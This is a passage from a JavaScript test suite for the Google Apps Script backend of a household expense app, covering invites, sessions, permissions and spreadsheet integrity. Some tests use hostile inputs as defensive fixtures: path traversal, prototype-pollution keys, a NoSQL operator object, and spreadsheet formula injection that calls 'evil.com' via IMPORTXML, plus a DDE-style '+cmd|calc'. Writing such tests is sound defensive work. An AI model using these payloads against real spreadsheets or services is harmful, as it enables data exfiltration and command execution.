/* Testes do porteiro rodando no emulador do Google: funcionamento, permissões e segurança. */
(function () {
  const N = window.NuvemTeste;
  const C = window.Comum;
  const HOJE = new Intl.DateTimeFormat('en-CA', { timeZone: 'America/Sao_Paulo' }).format(new Date());
  const MES = HOJE.slice(0, 7);
  let seqOp = 0;

  function lanc(extra) {
    return Object.assign({ data: HOJE, descricao: 'Mercado teste', grupo: 'Essencial', categoria: 'Alimentação', subcategoria: 'Mercado',
      forma: 'Crédito', origem: 'Manual', valor: 123.45, observacoes: '', estabelecimento: 'MERCADO SOL' }, extra || {});
  }
  function op(tabela, acao, id, dados, versao) { return { op_id: 'op' + (++seqOp), tabela, acao, id, dados, versao }; }
  function novoId(p) { return (p || 'L') + Math.random().toString(36).slice(2, 12) + Date.now().toString(36); }
  function sync(estado, sessao, ops, extra) { return N.pedido(estado, 'sincronizar', Object.assign({ cursor: -1, ops: ops || [], periodo: 13 }, extra || {}), sessao); }
  function idsDe(resp, tabela) { return resp.dados.tabelas[tabela].ids; }
  function linhasAba(estado, nome) { return N.aba(estado, nome); }
  const JPEG = btoa(String.fromCharCode(0xFF, 0xD8, 0xFF, 0xE0, 0, 0x10, 0x4A, 0x46, 0x49, 0x46, 0, 1, 1, 0, 0, 1));

  // ─────────── Configuração ───────────
  teste('porteiro: configurar cria abas, taxonomia, mestre, pastas e gatilho; repetir é seguro', async () => {
    const { estado } = await N.novaConta();
    const p = estado.planilhas[estado.planilhaAtiva];
    ['Lançamentos', 'Itens', 'Estabelecimentos', 'Regras_Produto', 'Metas', 'Compras', 'Previsão_Ajustes', 'Documentos', 'Holerites', 'Entrada de Despesas', 'Melhorias',
      'Taxonomia', 'Pessoas', '_Sessões', '_Convites', 'Registro', '_Config']
      .forEach((n) => ok(p.abas.some((a) => a.nome === n), 'aba ' + n));
    ok(p.abas.find((a) => a.nome === '_Sessões').oculta, 'sessões oculta');
    ok(linhasAba(estado, 'Taxonomia').length > 30, 'taxonomia padrão');
    const pessoas = linhasAba(estado, 'Pessoas');
    igual(pessoas[1].slice(0, 4), ['mestre@exemplo.com', 'mestre', 'mestre', 'ativo']);
    ok(Object.values(estado.drive.pastas).some((x) => x.nome === 'Backups'), 'pasta Backups');
    igual(estado.gatilhos, ['rotinaDiaria']);
    N.rodar(estado, 'configurarConta()');
    igual(estado.gatilhos.length, 1, 'gatilho não duplica');
    igual(linhasAba(estado, 'Pessoas').filter((l) => l[0]).length, 2, 'mestre não duplica');
    igual(p.nome, 'Controle de gastos — Banco de dados');
  });

  teste('porteiro: outra conta Google não consegue reconfigurar a planilha', async () => {
    const { estado } = await N.novaConta();
    estado.dono = 'intruso@exemplo.com';
    let erro = null;
    try { N.rodar(estado, 'configurarConta()'); } catch (e) { erro = e; }
    ok(erro && /já foi configurada/.test(erro.message), 'recusou');
  });

  // ─────────── Entrada de pedidos ───────────
  teste('porteiro: pedidos malformados ou sem sessão são recusados', async () => {
    const { estado } = await N.novaConta();
    ok(N.pedido(estado, 'ping', {}).ok, 'ping sem sessão');
    erroCodigo(JSON.parse(N.pedidoBruto(estado, 'não é json')), 'entrada_invalida');
    erroCodigo(JSON.parse(N.pedidoBruto(estado, JSON.stringify({ v: 2, acao: 'ping' }))), 'entrada_invalida');
    erroCodigo(N.pedido(estado, 'inexistente', {}), 'entrada_invalida');
    erroCodigo(N.pedido(estado, '__proto__', {}), 'entrada_invalida');
    erroCodigo(N.pedido(estado, 'constructor', {}), 'entrada_invalida');
    erroCodigo(N.pedido(estado, 'sincronizar', {}), 'sessao_invalida');
    erroCodigo(N.pedido(estado, 'sincronizar', {}, 'a'.repeat(64)), 'sessao_invalida');
    erroCodigo(N.pedido(estado, 'sincronizar', {}, '../../etc'), 'sessao_invalida');
    erroCodigo(N.pedido(estado, 'pessoas_listar', {}, null), 'sessao_invalida');
  });

  teste('porteiro: código novo numa planilha antiga cria sozinho as abas/colunas que faltam (sem apagar nada)', async () => {
    const conta = await N.novaConta();
    const p = conta.estado.planilhas[conta.estado.planilhaAtiva];
    sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId('L'), lanc())]));
    // simula a planilha da versão 1: sem Melhorias, sem a coluna "IA vinculada" e com versao_esquema = 1
    p.abas = p.abas.filter((a) => a.nome !== 'Melhorias');
    const ses = p.abas.find((a) => a.nome === '_Sessões');
    const j = ses.valores[0].indexOf('IA vinculada');
    ok(j >= 0, 'a coluna existia');
    ses.valores.forEach((l) => { if (l) l.splice(j, 1); });
    N.rodar(conta.estado, "definirConfig('versao_esquema', '1')");
    const r = sucesso(sync(conta.estado, conta.sessaoMestre));
    igual(r.tabelas.lancamentos.ids.length, 1, 'dados preservados');
    ok(linhasAba(conta.estado, 'Melhorias')[0].indexOf('Melhoria') >= 0, 'aba nova criada');
    ok(linhasAba(conta.estado, '_Sessões')[0].indexOf('IA vinculada') >= 0, 'coluna nova criada');
    igual(N.rodar(conta.estado, "config('versao_esquema')"), String(N.rodar(conta.estado, 'ESQUEMA_VERSAO')));
  });

  teste('porteiro: erro interno não vaza detalhes técnicos para o app', async () => {
    const conta = await N.novaConta();
    const p = conta.estado.planilhas[conta.estado.planilhaAtiva];
    p.abas = p.abas.filter((a) => a.nome !== 'Metas');
    const r = sync(conta.estado, conta.sessaoMestre);
    erroCodigo(r, 'planilha_invalida');
    ok(!/at |stack|\.gs|Exception/.test(JSON.stringify(r)), 'sem stack trace');
  });

  teste('porteiro: menu Endereços só salva porteiro que responde (o Google pode devolver endereço de outra implantação)', async () => {
    const conta = await N.novaConta();
    const e = conta.estado;
    const certo = 'https://script.google.com/macros/s/AKfycbCERTO1234567/exec', morto = 'https://script.google.com/macros/s/AKfycbMORTO1234567/exec';
    e.urlPorteiro = morto;
    e.fetch.push({ url: certo, codigo: 200, corpo: JSON.stringify({ ok: true, dados: { porteiro: 'Controle de gastos', versao: 'x' } }) });
    const alertas = []; let resposta = '';
    e._ui = { Button: { OK: 'OK', CANCEL: 'CANCEL' }, ButtonSet: { OK: 'OK', OK_CANCEL: 'OC' }, alert: (...a) => { alertas.push(a.join(' ')); },
      prompt: (t) => ({ getSelectedButton: () => 'OK', getResponseText: () => (/porteiro/.test(t) ? resposta : 'https://exemplo.github.io/app/') }) };
    const salvo = () => N.rodar(e, "config('url_porteiro')");
    resposta = morto; N.rodar(e, 'menuEnderecos()');
    ok(salvo() !== morto && /não respondeu/.test(alertas.join(' ')), 'endereço que não responde é recusado');
    resposta = certo; N.rodar(e, 'menuEnderecos()');
    igual(salvo(), certo);
    igual(N.rodar(e, 'urlPorteiro()'), certo, 'convite usa o salvo, não o que o Google devolve');
    resposta = ''; N.rodar(e, 'menuEnderecos()');
    igual(salvo(), certo, 'repetir o menu mantém o que funciona, sem perguntar');
  });

  // ─────────── Convites e sessões ───────────
  teste('porteiro: convite é de uso único, expira e não aceita formato estranho', async () => {
    const conta = await N.novaConta();
    const c = sucesso(N.pedido(conta.estado, 'pessoa_convidar', { email: 'bia@exemplo.com', nome: 'Bia' }, conta.sessaoMestre));
    ok(/^CG1\.[A-Za-z0-9_-]+\.[a-f0-9]{32}$/.test(c.codigo), 'formato do código');
    igual(atob(c.codigo.split('.')[1].replace(/-/g, '+').replace(/_/g, '/')), conta.estado.urlPorteiro, 'código leva o endereço do porteiro');
    ok(c.enviado && conta.estado.emails.length === 1, 'e-mail enviado');
    ok(conta.estado.emails[0].body.indexOf(c.codigo) >= 0, 'código no e-mail');
    const seg = N.segredoDoCodigo(c.codigo);
    sucesso(N.pedido(conta.estado, 'resgatar_convite', { codigo: seg, aparelho: 'Android' }));
    erroCodigo(N.pedido(conta.estado, 'resgatar_convite', { codigo: seg }), 'convite_invalido', 'reuso');
    erroCodigo(N.pedido(conta.estado, 'resgatar_convite', { codigo: 'x' }), 'convite_invalido');
    erroCodigo(N.pedido(conta.estado, 'resgatar_convite', { codigo: { $ne: 1 } }), 'convite_invalido');
    const c2 = sucesso(N.pedido(conta.estado, 'pessoa_convidar', { email: 'outra@exemplo.com' }, conta.sessaoMestre));
    N.rodar(conta.estado, "(function(){ var t = new Tabela('convites'); t.ler().forEach(function(c){ c.expiraEm = new Date(Date.now()-1000).toISOString(); t.escreverLinha(c); }); })()");
    erroCodigo(N.pedido(conta.estado, 'resgatar_convite', { codigo: N.segredoDoCodigo(c2.codigo) }), 'convite_invalido', 'expirado');
  });

  teste('porteiro: novo convite invalida o anterior da mesma pessoa', async () => {
    const conta = await N.novaConta();
    const a = sucesso(N.pedido(conta.estado, 'pessoa_convidar', { email: 'f@exemplo.com' }, conta.sessaoMestre));
    const b = sucesso(N.pedido(conta.estado, 'pessoa_convidar', { email: 'f@exemplo.com' }, conta.sessaoMestre));
    erroCodigo(N.pedido(conta.estado, 'resgatar_convite', { codigo: N.segredoDoCodigo(a.codigo) }), 'convite_invalido');
    sucesso(N.pedido(conta.estado, 'resgatar_convite', { codigo: N.segredoDoCodigo(b.codigo) }));
  });

  teste('porteiro: limite de tentativas erradas de convite', async () => {
    const conta = await N.novaConta();
    for (let i = 0; i < 30; i++) N.pedido(conta.estado, 'resgatar_convite', { codigo: 'f'.repeat(32) });
    erroCodigo(N.pedido(conta.estado, 'resgatar_convite', { codigo: 'f'.repeat(32) }), 'muitas_tentativas');
    ok(N.pedido(conta.estado, 'sincronizar', { ops: [] }, conta.sessaoMestre).ok, 'quem já tem sessão continua');
  });

  teste('porteiro: segredos nunca ficam gravados em texto (só hash)', async () => {
    const conta = await N.novaConta();
    const tudo = JSON.stringify(conta.estado.planilhas);
    ok(tudo.indexOf(conta.sessaoMestre) < 0, 'sessão não aparece na planilha');
    ok(tudo.indexOf(N.segredoDoCodigo(conta.codigoMestre)) < 0, 'convite não aparece na planilha');
    sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId(), lanc())]);
    ok(JSON.stringify(linhasAba(conta.estado, 'Registro')).indexOf(conta.sessaoMestre) < 0, 'registro sem sessão');
  });

  teste('porteiro: sair e revogar aparelho encerram a sessão', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    sucesso(N.pedido(conta.estado, 'sair', {}, sF));
    erroCodigo(sync(conta.estado, sF), 'sessao_invalida');
    const sF2 = N.conectarConvidado(conta, 'bia@exemplo.com');
    const lista = sucesso(N.pedido(conta.estado, 'pessoas_listar', {}, conta.sessaoMestre));
    const bia = lista.pessoas.find((p) => p.email === 'bia@exemplo.com');
    igual(bia.aparelhos.length, 1);
    const mestre = lista.pessoas.find((p) => p.papel === 'mestre');
    erroCodigo(N.pedido(conta.estado, 'sessao_revogar', { id: mestre.aparelhos[0].id }, sF2), 'sem_permissao', 'convidado não derruba o mestre');
    sucesso(N.pedido(conta.estado, 'sessao_revogar', { id: bia.aparelhos[0].id }, conta.sessaoMestre));
    erroCodigo(sync(conta.estado, sF2), 'sessao_invalida');
  });

  teste('porteiro: remover convidado corta acesso na hora (e o app é avisado para apagar os dados)', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    sucesso(sync(conta.estado, sF));
    sucesso(N.pedido(conta.estado, 'pessoa_remover', { email: 'bia@exemplo.com' }, conta.sessaoMestre));
    const r = sync(conta.estado, sF);
    ok(!r.ok && ['acesso_revogado', 'sessao_invalida'].indexOf(r.erro.codigo) >= 0, 'recusado: ' + JSON.stringify(r));
    erroCodigo(N.pedido(conta.estado, 'pessoa_remover', { email: 'mestre@exemplo.com' }, conta.sessaoMestre), 'entrada_invalida', 'mestre não se remove');
  });

  // ─────────── Permissões ───────────
  teste('porteiro: convidado não administra pessoas nem vira mestre', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    erroCodigo(N.pedido(conta.estado, 'pessoas_listar', {}, sF), 'sem_permissao');
    erroCodigo(N.pedido(conta.estado, 'pessoa_convidar', { email: 'x@exemplo.com' }, sF), 'sem_permissao');
    erroCodigo(N.pedido(conta.estado, 'pessoa_atualizar', { email: 'bia@exemplo.com', permissoes: C.permissoesTotais() }, sF), 'sem_permissao');
    erroCodigo(N.pedido(conta.estado, 'documento_apagar', { id: 'Dabcdefgh' }, sF), 'sem_permissao');
    const r = sucesso(sync(conta.estado, sF));
    igual(r.pessoa.papel, 'convidado');
    ok(r.permissoes.lanc_outros_ver === false, 'padrão: não vê lançamentos dos outros');
    ok(!('restritas' in r), 'convidado não recebe a lista de categorias restritas');
  });

  teste('porteiro: visibilidade padrão — próprios sim, dos outros não, totais sim', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const idM = novoId(), idF = novoId();
    sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', idM, lanc({ valor: 100 }))]));
    const r = sucesso(sync(conta.estado, sF, [op('lancamentos', 'criar', idF, lanc({ valor: 50 }))]));
    igual(r.resultados[0].status, 'ok');
    igual(r.tabelas.lancamentos.ids, [idF], 'só o próprio');
    const ag = r.agregados.meses[MES]['Alimentação|Mercado'];
    perto(ag[0], 150, 'totais da casa incluem o mestre');
    const rm = sucesso(sync(conta.estado, conta.sessaoMestre));
    igual(rm.tabelas.lancamentos.ids.sort(), [idM, idF].sort(), 'mestre vê tudo');
  });

  teste('porteiro: sem "totais da casa" o convidado só soma o que é dele', async () => {
    const conta = await N.novaConta();
    const perms = C.permissoesPadrao(); perms.totais_ver = false;
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com', perms);
    sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', novoId(), lanc({ valor: 100 }))]);
    const r = sucesso(sync(conta.estado, sF, [op('lancamentos', 'criar', novoId(), lanc({ valor: 50 }))]));
    perto(r.agregados.meses[MES]['Alimentação|Mercado'][0], 50);
  });

  teste('porteiro: categoria restrita some de tudo para o convidado (lista, totais, itens, metas, aprendizado, taxonomia)', async () => {
    const conta = await N.novaConta();
    const perms = C.permissoesPadrao(); perms.lanc_outros_ver = true;
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com', perms, ['Saúde']);
    const idS = novoId(), idA = novoId();
    sucesso(sync(conta.estado, conta.sessaoMestre, [
      op('lancamentos', 'criar', idS, lanc({ categoria: 'Saúde', subcategoria: 'Consultas/Tratamentos', descricao: 'Dentista', valor: 300 })),
      op('lancamentos', 'criar', idA, lanc({ valor: 40 })),
      op('itens', 'criar', novoId('I'), { data: HOJE, produto: 'Remédio X', descricao: 'Remédio X 20cpr', categoria: 'Saúde', estabelecimento: 'Farmácia', quantidade: 1, valorUnitario: 80, valorTotal: 80, lancamento: idS }),
      op('itens', 'criar', novoId('I'), { data: HOJE, produto: 'Sem categoria', descricao: 'x', categoria: '', estabelecimento: 'F', quantidade: 1, valorUnitario: 5, valorTotal: 5, lancamento: idS }),
      op('metas', 'criar', novoId('M'), { categoria: 'Saúde', subcategoria: '', valor: 1000 }),
      op('estabelecimentos', 'criar', novoId('E'), { padrao: 'CLINICA PSI', nome: 'Clínica', categoria: 'Saúde', subcategoria: 'Consultas/Tratamentos', grupo: 'Essencial' })
    ]));
    const r = sucesso(sync(conta.estado, sF));
    igual(r.tabelas.lancamentos.ids, [idA], 'lançamento de Saúde escondido');
    igual(r.tabelas.itens.ids.length, 0, 'itens ligados a Saúde escondidos');
    igual(r.tabelas.metas.ids.length, 0, 'meta de Saúde escondida');
    igual(r.tabelas.estabelecimentos.ids.length, 0, 'estabelecimento de Saúde escondido');
    ok(!r.taxonomia.some((t) => t.categoria === 'Saúde'), 'taxonomia sem Saúde');
    ok(!JSON.stringify(r.agregados).includes('Saúde'), 'totais sem Saúde');
    ok(!JSON.stringify(r).includes('Dentista'), 'nada vaza na resposta');
    const rc = sucesso(sync(conta.estado, sF, [op('lancamentos', 'criar', novoId(), lanc({ categoria: 'Saúde', subcategoria: 'Farmácia' }))]));
    igual(rc.resultados[0].status, 'recusado', 'não cria em categoria restrita');
  });

  teste('porteiro: edição limitada de verdade (RF-07a)', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const idM = novoId(), idF = novoId();
    sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', idM, lanc())]);
    sync(conta.estado, sF, [op('lancamentos', 'criar', idF, lanc({ valor: 10 }))]);
    let r = sucesso(sync(conta.estado, sF, [op('lancamentos', 'alterar', idM, lanc({ valor: 1 }), 1), op('lancamentos', 'excluir', idM, null, 1)]));
    igual(r.resultados.map((x) => x.status), ['recusado', 'recusado'], 'não mexe no do mestre');
    r = sucesso(sync(conta.estado, sF, [op('lancamentos', 'alterar', idF, lanc({ valor: 11 }), 1)]));
    igual(r.resultados[0].status, 'ok', 'corrige o próprio');
    const perms = C.permissoesPadrao(); perms.lanc_outros_editar = true;
    sucesso(N.pedido(conta.estado, 'pessoa_atualizar', { email: 'bia@exemplo.com', permissoes: perms }, conta.sessaoMestre));
    r = sucesso(sync(conta.estado, sF, [op('lancamentos', 'alterar', idM, lanc({ valor: 2 }), 1)]));
    igual(r.resultados[0].status, 'ok', 'com permissão, corrige o do mestre');
    ok(r.reset, 'mudança de permissão força recarga completa');
    const perms2 = C.permissoesPadrao(); perms2.lanc_proprios_editar = false;
    sucesso(N.pedido(conta.estado, 'pessoa_atualizar', { email: 'bia@exemplo.com', permissoes: perms2 }, conta.sessaoMestre));
    r = sucesso(sync(conta.estado, sF, [op('lancamentos', 'criar', novoId(), lanc())]));
    igual(r.resultados[0].status, 'recusado', 'sem permissão de lançar');
    const reg = JSON.stringify(linhasAba(conta.estado, 'Registro'));
    ok(reg.includes('permissoes_alteradas') && reg.includes('Lançamentos dos outros: editar LIGADO'), 'alteração de permissão registrada (RF-07e)');
  });

  teste('porteiro: documento com mês de referência ganha o nome padrão "AA,MM"', async () => {
    const conta = await N.novaConta();
    const PDF = btoa('%PDF-1.4 teste 123456');
    let r = sucesso(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'holerite', nome: 'Recibo_pagamento_xyz.pdf', mime: 'application/pdf', base64: PDF, competencia: '2026-03', complemento: 'plr' }, conta.sessaoMestre));
    igual([r.documento.nome, r.documento.competencia], ['26,03 - plr.pdf', '2026-03']);
    r = sucesso(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'fatura', nome: 'fatura.pdf', mime: 'application/pdf', base64: PDF, competencia: '2026-12' }, conta.sessaoMestre));
    igual(r.documento.nome, '26,12.pdf');
    r = sucesso(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'nota', nome: 'nota_x.jpg', mime: 'image/jpeg', base64: JPEG, competencia: '2026-12' }, conta.sessaoMestre));
    igual(r.documento.nome, 'nota_x.jpg', 'nota mantém o nome');
  });

  teste('porteiro: gasto escrito (texto) vai como nota aguardando transcrição; texto não vale para extrato nem com controle', async () => {
    const conta = await N.novaConta();
    const txt = (t) => btoa(String.fromCharCode(...new TextEncoder().encode(t)));
    const r = sucesso(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'nota', nome: 'texto_2026-12-12.txt', mime: 'text/plain', base64: txt('pix 113,29 pro Diogo 03/11, carona'), status: 'aguardando transcrição', observacoes: 'texto: pix 113,29 pro Diogo 03/11, carona' }, conta.sessaoMestre));
    igual([r.documento.nome, r.documento.status], ['texto_2026-12-12.txt', 'aguardando transcrição']);
    const ob = sucesso(N.pedido(conta.estado, 'documento_obter', { id: r.documento.id }, conta.sessaoMestre));
    igual([ob.mime, new TextDecoder().decode(Uint8Array.from(atob(ob.base64), (c) => c.charCodeAt(0)))], ['text/plain', 'pix 113,29 pro Diogo 03/11, carona']);
    erroCodigo(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'extrato', nome: 'x.txt', mime: 'text/plain', base64: txt('qualquer coisa') }, conta.sessaoMestre), 'entrada_invalida', 'texto só para nota');
    erroCodigo(N.pedido(conta.estado, 'documento_enviar', { id: novoId('D'), tipo: 'nota', nome: 'x.txt', mime: 'text/plain', base64: btoa('abc\u0000<script>') }, conta.sessaoMestre), 'entrada_invalida', 'caractere de controle recusado');
  });

  teste('porteiro: arquivos colocados direto no Drive entram em Documentos e perdem o "Cópia de"', async () => {
    const conta = await N.novaConta();
    const pastas = JSON.parse(N.rodar(conta.estado, "config('pastas')"));
    const arqs = conta.estado.drive.arquivos;
    const novo = (tipo, nome, mime) => { const id = 'FX' + Object.keys(arqs).length; arqs[id] = { id, nome, pasta: pastas[tipo], mime: mime || 'application/pdf', conteudo: btoa('%PDF-1.4 x'), criado: new Date().toISOString(), lixeira: false }; return id; };
    const ant = C.somarMeses(MES, -1), velho = C.somarMeses(MES, -3);
    const aa = (m) => m.slice(2, 4) + ',' + m.slice(5, 7);
    const idE = novo('extrato', 'Cópia de ' + aa(ant)), idV = novo('extrato', 'Cópia de ' + aa(velho) + '.pdf'), idF = novo('fatura', aa(MES)),
      idX = novo('fatura', 'Cópia de Problema.xlsx', 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'), idN = novo('nota', 'Cópia de Nota 1.pdf');
    const r = sucesso(N.pedido(conta.estado, 'documentos_varrer', {}, conta.sessaoMestre));
    igual([r.novos, r.aguardando.length, r.renomeados], [3, 2, 5], "5 renomeados: 4 sem o Cópia de + 1 só com .pdf");
    igual([arqs[idE].nome, arqs[idV].nome, arqs[idF].nome, arqs[idX].nome, arqs[idN].nome], [aa(ant) + '.pdf', aa(velho) + '.pdf', aa(MES) + '.pdf', 'Problema.xlsx', 'Nota 1.pdf']);
    const docs = N.rodar(conta.estado, "new Tabela('documentos').ler()");
    const por = (id) => docs.find((d) => d.arquivo === id);
    igual([por(idE).status, por(idE).competencia, por(idV).status, por(idF).status], ['aguardando leitura', ant, 'lido', 'aguardando leitura']);
    ok(!por(idX) && !por(idN), 'planilha e nota não viram extrato/fatura');
    igual(sucesso(N.pedido(conta.estado, 'documentos_varrer', {}, conta.sessaoMestre)).novos, 0, 'não registra duas vezes');
        erroCodigo(N.pedido(conta.estado, 'documentos_varrer', {}, N.conectarConvidado(conta, 'bia@exemplo.com')), 'sem_permissao', 'só o mestre varre');
  });

  teste('porteiro: metas guardam histórico (cada mês herda; mudar vale a partir do mês)', async () => {
    const conta = await N.novaConta();
    let r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('metas', 'criar', novoId('M'), { categoria: 'Alimentação', subcategoria: '', valor: 2000, desde: '' })]));
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('metas', 'criar', novoId('M'), { categoria: 'Alimentação', subcategoria: '', valor: 2500, desde: '2026-12' })]));
    igual(r.resultados[0].status, 'ok');
    const lista = r.tabelas.metas.alterados.filter((m) => m.categoria === 'Alimentação').map((m) => [m.desde || '', m.valor]).sort();
    igual(lista, [['', 2000], ['2026-12', 2500]], 'a antiga continua para os meses anteriores');
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('metas', 'criar', novoId('M'), { categoria: 'Alimentação', subcategoria: '', valor: 2600, desde: '2026-12' })]));
    igual(r.tabelas.metas.alterados.filter((m) => m.desde === '2026-12').map((m) => m.valor), [2600], 'mesmo mês atualiza, não duplica');
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('metas', 'criar', novoId('M'), { categoria: 'Alimentação', subcategoria: '', valor: 1, desde: '2026-13' })]));
    igual(r.resultados[0].status, 'recusado', 'mês inválido');
  });

  teste('porteiro: metas, compras e aprendizado respeitam ver/editar', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    let r = sucesso(sync(conta.estado, sF, [
      op('metas', 'criar', novoId('M'), { categoria: 'Alimentação', subcategoria: '', valor: 2000 }),
      op('compras', 'criar', novoId('C'), { item: 'Leite', quantidade: '2' }),
      op('estabelecimentos', 'criar', novoId('E'), { padrao: 'MERCADO SOL FILIAL', nome: 'Mercado Sol', categoria: 'Alimentação', subcategoria: 'Mercado', grupo: 'Essencial' })
    ]));
    igual(r.resultados.map((x) => x.status), ['recusado', 'ok', 'ok'], 'metas: só ver; compras e aprender: editar');
    const perms = C.permissoesPadrao(); perms.compras_ver = false; perms.compras_editar = false;
    sucesso(N.pedido(conta.estado, 'pessoa_atualizar', { email: 'bia@exemplo.com', permissoes: perms }, conta.sessaoMestre));
    r = sucesso(sync(conta.estado, sF));
    igual(r.tabelas.compras.ids.length, 0, 'sem ver compras');
  });

  // ─────────── Integridade da planilha ───────────
  teste('porteiro: texto malicioso não vira fórmula na planilha', async () => {
    const conta = await N.novaConta();
    const id = novoId();
    const r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', id, lanc({ descricao: '=IMPORTXML("http://evil.com","//a")', observacoes: '+cmd|calc', estabelecimento: '@SUM(1)' }))]));
    igual(r.resultados[0].status, 'ok');
    ok(!JSON.stringify(conta.estado.planilhas).includes('#FORMULA!'), 'nenhuma fórmula na planilha');
    const l = r.tabelas.lancamentos.alterados.find((x) => x.id === id);
    igual(l.descricao, '=IMPORTXML("http://evil.com","//a")', 'texto volta igual');
    const r2 = sucesso(sync(conta.estado, conta.sessaoMestre, [], { cursor: r.cursor, assinatura: r.assinatura }));
    igual(r2.tabelas.lancamentos.alterados.length, 0, 'não é visto como edição manual');
  });

  teste('porteiro: o Planilhas não converte texto em número/data', async () => {
    const conta = await N.novaConta();
    const id = novoId();
    const r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', id, lanc({ descricao: '12/10', observacoes: '00123' }))]));
    const l = r.tabelas.lancamentos.alterados.find((x) => x.id === id);
    igual([l.descricao, l.observacoes], ['12/10', '00123']);
  });

  teste('porteiro: validação recusa dados inválidos sem gravar nada', async () => {
    const conta = await N.novaConta();
    const r = sucesso(sync(conta.estado, conta.sessaoMestre, [
      op('lancamentos', 'criar', novoId(), lanc({ data: '2026-02-30' })),
      op('lancamentos', 'criar', novoId(), lanc({ valor: 0 })),
      op('lancamentos', 'criar', novoId(), lanc({ categoria: 'Inventada' })),
      op('lancamentos', 'criar', 'curto', lanc()),
      op('lancamentos', 'apagar_tudo', novoId(), lanc()),
      op('pessoas', 'criar', novoId(), {}),
      op('lancamentos', 'criar', novoId(), null)
    ]));
    ok(r.resultados.every((x) => x.status === 'recusado'), JSON.stringify(r.resultados));
    igual(r.tabelas.lancamentos.ids.length, 0);
  });

  teste('porteiro: operações repetidas (reenvio offline) não duplicam', async () => {
    const conta = await N.novaConta();
    const id = novoId();
    const o = op('lancamentos', 'criar', id, lanc());
    sync(conta.estado, conta.sessaoMestre, [o]);
    const r = sucesso(sync(conta.estado, conta.sessaoMestre, [o, o]));
    igual(r.resultados.map((x) => x.status), ['ok', 'ok']);
    igual(r.tabelas.lancamentos.ids, [id]);
    const alt = op('lancamentos', 'alterar', id, lanc({ valor: 9 }), 1);
    sync(conta.estado, conta.sessaoMestre, [alt]);
    igual(sucesso(sync(conta.estado, conta.sessaoMestre, [alt])).resultados[0].status, 'ok', 'reenvio de alteração já aplicada');
  });

  teste('porteiro: conflito entre dois aparelhos é devolvido, não sobrescrito (RF-51)', async () => {
    const conta = await N.novaConta();
    const perms = C.permissoesTotais();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com', perms);
    const id = novoId();
    sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', id, lanc({ valor: 100 }))]);
    sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'alterar', id, lanc({ valor: 110 }), 1)]));
    const r = sucesso(sync(conta.estado, sF, [op('lancamentos', 'alterar', id, lanc({ valor: 120 }), 1)]));
    igual(r.resultados[0].status, 'conflito');
    igual(r.resultados[0].atual.valor, 110, 'devolve a versão atual');
    const del = sucesso(sync(conta.estado, sF, [op('lancamentos', 'excluir', id, null, 1)]));
    igual(del.resultados[0].status, 'conflito', 'excluir versão antiga também é conflito');
  });

  teste('porteiro: id já usado por outra pessoa é recusado', async () => {
    const conta = await N.novaConta();
    const sF = N.conectarConvidado(conta, 'bia@exemplo.com');
    const id = novoId();
    sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', id, lanc())]);
    igual(sucesso(sync(conta.estado, sF, [op('lancamentos', 'criar', id, lanc())])).resultados[0].status, 'recusado');
  });

  teste('porteiro: edição manual na planilha vale no app (RF-16, RF-20)', async () => {
    const conta = await N.novaConta();
    const id = novoId();
    let r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', id, lanc({ valor: 100 }))]));
    const cursor = r.cursor, assinatura = r.assinatura;
    N.editarCelula(conta.estado, 'Lançamentos', 2, 'Valor (R$)', 150);
    r = sucesso(sync(conta.estado, conta.sessaoMestre, [], { cursor, assinatura }));
    igual(r.reset, false);
    const l = r.tabelas.lancamentos.alterados.find((x) => x.id === id);
    ok(l && l.valor === 150 && l.versao === 2 && l.alteradoPor === 'planilha', 'edição manual chega com versão nova: ' + JSON.stringify(l));
    const conf = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'alterar', id, lanc({ valor: 99 }), 1)], { cursor: r.cursor, assinatura }));
    igual(conf.resultados[0].status, 'conflito', 'celular com versão velha não sobrescreve a planilha');
  });

  teste('porteiro: linha digitada direto na planilha ganha ID; ID duplicado é corrigido; linha apagada some', async () => {
    const conta = await N.novaConta();
    const id = novoId();
    let r = sucesso(sync(conta.estado, conta.sessaoMestre, [op('lancamentos', 'criar', id, lanc())]));
    const aba = linhasAba(conta.estado, 'Lançamentos');
    const cab = aba[0];
    const nova = cab.map(() => '');
    nova[cab.indexOf('Data')] = new Date(2026, 11, 1, 12); nova[cab.indexOf('Descrição')] = 'Digitado no PC';
